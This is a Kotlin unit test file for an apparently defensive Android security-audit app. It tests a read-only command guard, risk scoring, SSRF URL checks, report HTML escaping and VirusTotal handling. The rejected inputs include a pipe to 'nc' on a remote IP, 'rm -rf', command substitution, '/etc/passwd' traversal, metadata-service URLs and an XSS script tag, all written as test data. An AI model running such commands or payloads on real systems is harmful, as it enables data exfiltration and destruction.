package com.example

import com.example.data.export.ReportExporter
import com.example.data.local.prefs.AndroidKeystoreApiKeyStore
import com.example.data.local.prefs.InMemoryApiKeyStore
import com.example.data.remote.InMemoryVtCacheStore
import com.example.data.remote.VirusTotalApi
import com.example.data.remote.VirusTotalRepository
import com.example.data.remote.VtAttributes
import com.example.data.remote.VtConnectionTestResult
import com.example.data.remote.VtFileData
import com.example.data.remote.VtFileResponse
import com.example.data.remote.VtStats
import com.example.data.repository.SentinelRepository
import com.example.domain.ioc.BundledIocCatalog
import com.example.domain.ioc.IocIndicator
import com.example.domain.ioc.IocType
import com.example.domain.ioc.Stix2Parser
import com.example.domain.model.AccessibilityEntry
import com.example.domain.model.ActiveVpnInfo
import com.example.domain.model.FindingSeverity
import com.example.domain.model.NetworkAndCertInfo
import com.example.domain.model.NetworkConnectionEntry
import com.example.domain.model.PackageAuditInfo
import com.example.domain.model.PrivilegeBackend
import com.example.domain.model.PrivilegeSurfaceInfo
import com.example.domain.model.ScanMode
import com.example.domain.model.ScanReport
import com.example.domain.model.SigningCertInfo
import com.example.domain.model.SystemIntegrityInfo
import com.example.domain.model.UserCaCertInfo
import com.example.domain.model.VirusTotalVerdict
import com.example.domain.scanner.ReadOnlyCommandGuard
import com.example.domain.scoring.RiskScoringEngine
import java.net.SocketTimeoutException
import java.net.UnknownHostException
import kotlinx.coroutines.test.runTest
import kotlinx.serialization.json.Json
import okhttp3.Headers
import okhttp3.MediaType.Companion.toMediaType
import okhttp3.ResponseBody.Companion.toResponseBody
import org.junit.Assert.assertEquals
import org.junit.Assert.assertFalse
import org.junit.Assert.assertTrue
import org.junit.Test
import retrofit2.Response

class ScannerModulesUnitTest {

  private fun basePkg(
    packageName: String = "com.example.sample",
    isSystem: Boolean = false,
    isHiddenForUser: Boolean = false,
    hasLauncher: Boolean = true,
    installerTrusted: Boolean = true,
    isDebuggable: Boolean = false,
    certs: List<SigningCertInfo> = emptyList(),
    accessibility: Boolean = false,
    admin: Boolean = false,
    exported: List<String> = emptyList()
  ) = PackageAuditInfo(
    packageName = packageName,
    appLabel = "Sample",
    versionName = "1.0",
    versionCode = 1L,
    uid = 10099,
    isSystemApp = isSystem,
    isUpdatedSystemApp = false,
    isEnabled = !isHiddenForUser,
    isHiddenOrUninstalledForUser = isHiddenForUser,
    hasLauncherActivity = hasLauncher,
    installerPackage = if (installerTrusted) "com.android.vending" else null,
    installerTrusted = installerTrusted,
    targetSdk = 35,
    minSdk = 26,
    isDebuggable = isDebuggable,
    isTestOnly = false,
    apkPath = "/data/app/sample/base.apk",
    apkSizeBytes = 2048L,
    apkSha256 = "e3b0c44298fc1c149afbf4c8996fb92427ae41e4649b934ca495991b7852b855",
    firstInstallTimeMs = 1L,
    lastUpdateTimeMs = 1L,
    signingCerts = certs,
    requestedPermissions = emptyList(),
    grantedDangerousPermissions = emptyList(),
    sensitivePermissions = emptyList(),
    unguardedExportedComponents = exported,
    isActiveAccessibilityService = accessibility,
    isActiveDeviceAdmin = admin,
    isRunningBackgroundService = false,
    riskScore = 0,
    severity = FindingSeverity.INFO,
    evidence = emptyList(),
    inspectedBy = PrivilegeBackend.NATIVE
  )

  @Test
  fun readOnlyCommandGuard_blocksInjectionBypassAndPrefixCollisions() {
    // Allowed canonical audit commands
    listOf(
      "pm list packages -u -f -i",
      "pm path com.example.app",
      "dumpsys package com.example.app",
      "dumpsys activity services",
      "getprop ro.boot.warranty_bit",
      "getenforce",
      "settings get secure rampart_blocked_adb_cmd",
      "ss -tunap",
      "ss -tuna",
      "cat /proc/net/tcp",
      "cat /proc/net/tcp6",
      "cat /proc/net/udp",
      "id",
      "uname -a"
    ).forEach { cmd ->
      assertTrue("Expected allowed command: $cmd", ReadOnlyCommandGuard.validate(cmd).isSuccess)
    }

    // Injection / metacharacter / prefix-collision / traversal vectors must fail
    listOf(
      "",
      "   ",
      "idiot",
      "getenforce2",
      "getprop_malicious",
      "getprop ro.build.tags | nc 185.1.2.3 4444",
      "pm list packages\nrm -rf /data/local/tmp/x",
      "pm list packages\rreboot",
      "dumpsys activity services & reboot",
      "getprop \$(id)",
      "getprop `id`",
      "cat /proc/net/tcp > /sdcard/leak.txt",
      "cat /proc/net/tcp < /dev/null",
      "cat /proc/net/../../etc/passwd",
      "cat /proc/net/arp",
      "settings put global adb_enabled 0",
      "pm uninstall --user 0 com.example.app",
      "pm disable-user com.example.app"
    ).forEach { bad ->
      assertTrue("Expected blocked command: $bad", ReadOnlyCommandGuard.validate(bad).isFailure)
    }
  }

  @Test
  fun scoringEngine_flagsResidualUninstalledApkAndSystemIntegrityAnomalies() {
    val residual = basePkg(
      packageName = "com.hidden.staged",
      isHiddenForUser = true,
      hasLauncher = false,
      installerTrusted = false
    )
    val pkgOut = RiskScoringEngine.scorePackage(residual, emptyList())
    assertTrue(pkgOut.findings.any { it.ruleId == "RULE_UNINSTALLED_RESIDUAL_APK" })
    assertTrue(pkgOut.packageInfo.riskScore >= 30)

    val compromisedSys = SystemIntegrityInfo(
      deviceModel = "Samsung SM-S938B",
      manufacturer = "samsung",
      androidVersion = "15",
      sdkInt = 35,
      securityPatch = "2026-01-05",
      buildFingerprint = "test/fp",
      buildTags = "test-keys",
      verifiedBootState = "green",
      flashLocked = "0",
      vbmetaState = "unlocked",
      selinuxMode = "Permissive",
      isSamsungDevice = true,
      knoxWarrantyBit = "1",
      knoxSupportVersion = "3.10",
      samsungAutoBlockerState = "Disabled",
      cscSalesCode = "XAA",
      adbEnabled = true,
      wirelessAdbEnabled = true,
      developerOptionsEnabled = true,
      deviceEncrypted = true,
      backendUsed = PrivilegeBackend.ADB_WIRELESS,
      inaccessibleFields = emptyList()
    )
    val sysFindings = RiskScoringEngine.auditSystemIntegrity(compromisedSys)
    assertTrue(sysFindings.any { it.ruleId == "RULE_SYS_TEST_KEYS" })
    assertTrue(sysFindings.any { it.ruleId == "RULE_SYS_BOOTLOADER_UNLOCKED" })
    assertTrue(sysFindings.any { it.ruleId == "RULE_SYS_SELINUX_PERMISSIVE" })
    assertTrue(sysFindings.any { it.ruleId == "RULE_SYS_KNOX_WARRANTY" })
    assertTrue(sysFindings.any { it.ruleId == "RULE_SYS_ADB_ENABLED" && it.severity == FindingSeverity.INFO })
  }

  @Test
  fun scoringEngine_auditsNetworkUserCaProxyVpnAndIocSockets() {
    val ioc = IocIndicator(
      id = "ioc-net-1",
      type = IocType.IP_ADDRESS,
      value = "185.220.101.4",
      family = "Pegasus C2",
      severity = FindingSeverity.CRITICAL,
      source = "Test",
      description = "Known C2 IP"
    )
    val net = NetworkAndCertInfo(
      activeVpns = listOf(ActiveVpnInfo("tun0", "VPN Transport Active", null)),
      userCaCerts = listOf(UserCaCertInfo("user:abc", "CN=RogueMITM", "CN=RogueMITM", "deadbeef", "AndroidCAStore")),
      privateDnsMode = "Off",
      privateDnsSpecifier = null,
      httpProxy = "192.168.1.50:8888",
      activeConnections = listOf(
        NetworkConnectionEntry("TCP", "10.0.0.5:45210", "185.220.101.4:443", "ESTABLISHED", "uid=10123", null)
      ),
      connectionsAccessible = true,
      connectionsInaccessibleReason = null,
      backendUsed = PrivilegeBackend.ADB_WIRELESS
    )
    val findings = RiskScoringEngine.auditNetworkAndCerts(net, listOf(ioc))
    assertTrue(findings.any { it.ruleId == "RULE_USER_CA_CERT" && it.severity == FindingSeverity.HIGH })
    assertTrue(findings.any { it.ruleId == "RULE_ACTIVE_VPN" && it.severity == FindingSeverity.INFO })
    assertTrue(findings.any { it.ruleId == "RULE_HTTP_PROXY" && it.severity == FindingSeverity.MEDIUM })
    assertTrue(findings.any { it.ruleId == "RULE_NETWORK_IOC_SOCKET" && it.severity == FindingSeverity.CRITICAL })
  }

  @Test
  fun scoringEngine_auditsAccessibilityPrivilegeSurface() {
    val pkg = basePkg(packageName = "com.trusted.helper", installerTrusted = true, accessibility = true)
    val surface = PrivilegeSurfaceInfo(
      accessibilityServices = listOf(
        AccessibilityEntry("id", "com.trusted.helper", ".HelperSvc", isEnabled = true, canRetrieveWindowContent = true, isSystemApp = false)
      ),
      deviceAdmins = emptyList(),
      runningServices = emptyList(),
      runningServicesAccessible = false,
      runningServicesNote = null,
      backendUsed = PrivilegeBackend.NATIVE
    )
    val findings = RiskScoringEngine.auditPrivilegeSurface(surface, listOf(pkg))
    assertTrue(findings.any { it.ruleId == "RULE_ACCESSIBILITY_ACTIVE_INFO" })
  }

  @Test
  fun iocFeedUrlValidation_blocksHttpAndPrivateNetworkSsrfTargets() {
    assertTrue(SentinelRepository.validateHttpsIocUrl("https://raw.githubusercontent.com/mvt-project/mvt-indicators/main/2021-07-18_pegasus/pegasus.stix2").isSuccess)
    listOf(
      "http://raw.githubusercontent.com/feed.stix2",
      "ftp://example.com/feed.json",
      "not-a-url",
      "https://localhost/feed.json",
      "https://127.0.0.1/feed.json",
      "https://10.0.0.1/feed.json",
      "https://192.168.1.1/feed.json",
      "https://172.16.0.5/feed.json",
      "https://169.254.169.254/latest/meta-data",
      "https://[::1]/feed.json",
      "https://printer.local/ioc.json"
    ).forEach { badUrl ->
      assertTrue("Expected SSRF/HTTP block for $badUrl", SentinelRepository.validateHttpsIocUrl(badUrl).isFailure)
    }
  }

  @Test
  fun reportExporter_escapesHtmlAndSingleQuotesAndRoundTripsJson() {
    val maliciousPkg = basePkg(
      packageName = "com.evil.<script>alert('xss')</script>",
      isDebuggable = true
    )
    val scored = RiskScoringEngine.scorePackage(maliciousPkg, BundledIocCatalog.indicators)
    val report = ScanReport(
      scanId = "XSS'1\"<>",
      startedAtEpochMs = 1000L,
      finishedAtEpochMs = 2500L,
      mode = ScanMode.DEEP,
      primaryBackend = PrivilegeBackend.ADB_WIRELESS,
      overallRiskScore = scored.packageInfo.riskScore,
      overallSeverity = scored.packageInfo.severity,
      totalPackagesAudited = 1,
      hiddenPackagesCount = 0,
      sideloadedPackagesCount = 0,
      suppressedFindingsCount = 0,
      packages = listOf(scored.packageInfo),
      findings = scored.findings,
      systemIntegrity = null,
      networkAndCerts = null,
      privilegeSurface = null,
      capabilities = emptyList()
    )

    val html = ReportExporter.toHtmlString(report)
    assertFalse(html.contains("<script>"))
    assertTrue(html.contains("&lt;script&gt;"))
    assertTrue(html.contains("&#39;xss&#39;"))

    val jsonStr = ReportExporter.toJsonString(report)
    val decoded = Json { ignoreUnknownKeys = true }.decodeFromString<ScanReport>(jsonStr)
    assertEquals(report.scanId, decoded.scanId)
    assertEquals(report.mode, decoded.mode)
  }

  @Test
  fun stix2Parser_handlesJsonArrayFlatObjectAndMalformedInput() {
    val arrayJson = """
      [
        {"type":"domain","value":"evil-c2.example","family":"Predator","severity":"CRITICAL"},
        {"type":"sha256","value":"e3b0c44298fc1c149afbf4c8996fb92427ae41e4649b934ca495991b7852b855","family":"Predator"}
      ]
    """.trimIndent()
    val parsedArray = Stix2Parser.parse(arrayJson, "ArrayTest")
    assertEquals(2, parsedArray.size)
    assertTrue(parsedArray.any { it.type == IocType.DOMAIN && it.value == "evil-c2.example" })
    assertTrue(parsedArray.any { it.type == IocType.FILE_SHA256 })

    assertTrue(Stix2Parser.parse("{ invalid json", "Bad").isEmpty())
    assertTrue(Stix2Parser.parse("", "Empty").isEmpty())
  }

  @Test
  fun apiKeyValidation_and_virusTotalErrorEdgeCases() = runTest {
    assertTrue(AndroidKeystoreApiKeyStore.validateApiKeyFormat("").isFailure)
    assertTrue(AndroidKeystoreApiKeyStore.validateApiKeyFormat("short").isFailure)
    assertTrue(AndroidKeystoreApiKeyStore.validateApiKeyFormat("abc def 123456789012").isFailure)
    assertTrue(AndroidKeystoreApiKeyStore.validateApiKeyFormat("a".repeat(64)).isSuccess)

    val keyStore = InMemoryApiKeyStore("a".repeat(64))
    val cache = InMemoryVtCacheStore()
    var now = 5_000_000L
    var mode = "429"
    val secretLeak = "a".repeat(64)

    val api = object : VirusTotalApi {
      override suspend fun getFileReport(apiKey: String, sha256: String): Response<VtFileResponse> {
        return when (mode) {
          "429" -> {
            val raw = okhttp3.Response.Builder()
              .code(429)
              .message("Too Many Requests")
              .protocol(okhttp3.Protocol.HTTP_1_1)
              .request(okhttp3.Request.Builder().url("https://www.virustotal.com/api/v3/files/$sha256").build())
              .headers(Headers.headersOf("Retry-After", "15"))
              .build()
            Response.error<VtFileResponse>("{}".toResponseBody("application/json".toMediaType()), raw)
          }
          "403" -> Response.error(403, "{}".toResponseBody("application/json".toMediaType()))
          "timeout" -> throw SocketTimeoutException("Read timed out $secretLeak")
          "offline" -> throw UnknownHostException("Unable to resolve host $secretLeak")
          "malicious" -> Response.success(
            VtFileResponse(VtFileData(sha256, VtAttributes(VtStats(malicious = 3, suspicious = 1, harmless = 40, undetected = 20))))
          )
          else -> Response.error(503, "{}".toResponseBody("text/plain".toMediaType()))
        }
      }
    }

    val repo = VirusTotalRepository(
      apiKeyStore = keyStore,
      cacheStore = cache,
      apiOverride = api,
      clock = { now },
      maxRequestsPerWindow = 4,
      windowMs = 60_000L,
      cacheTtlMs = 1_000L
    )

    val hash1 = "1".repeat(64)
    val hash2 = "2".repeat(64)
    val hash3 = "3".repeat(64)

    // 429 triggers Retry-After cooldown (15s)
    val r429 = repo.lookupSha256(hash1)
    assertEquals(VirusTotalVerdict.UNAVAILABLE, r429.verdict)
    val status = repo.getRateLimitStatus()
    assertTrue(status.cooldownRemainingSeconds in 14..15)

    // Subsequent call during cooldown short-circuits locally
    val duringCooldown = repo.testConnection()
    assertTrue(duringCooldown is VtConnectionTestResult.RateLimited)

    // Advance past cooldown and test timeout & offline redaction
    now += 20_000L
    mode = "timeout"
    val timeoutRes = repo.lookupSha256(hash1)
    assertEquals(VirusTotalVerdict.UNAVAILABLE, timeoutRes.verdict)
    assertFalse(timeoutRes.errorNote?.contains(secretLeak) == true)

    mode = "offline"
    val offlineRes = repo.lookupSha256(hash2)
    assertEquals(VirusTotalVerdict.UNAVAILABLE, offlineRes.verdict)
    assertTrue(offlineRes.errorNote?.contains("Offline", ignoreCase = true) == true)

    mode = "403"
    val res403 = repo.testConnection()
    assertTrue(res403 is VtConnectionTestResult.InvalidKey)

    // Cache expiration TTL check
    now += 65_000L
    mode = "malicious"
    val mal = repo.lookupSha256(hash3)
    assertEquals(VirusTotalVerdict.MALICIOUS, mal.verdict)
    assertFalse(mal.fromCache)
    val cached = repo.lookupSha256(hash3)
    assertTrue(cached.fromCache)

    // Expired after cacheTtlMs (1000ms) -> re-fetches
    now += 2_000L
    val refetched = repo.lookupSha256(hash3)
    assertFalse(refetched.fromCache)
  }
}
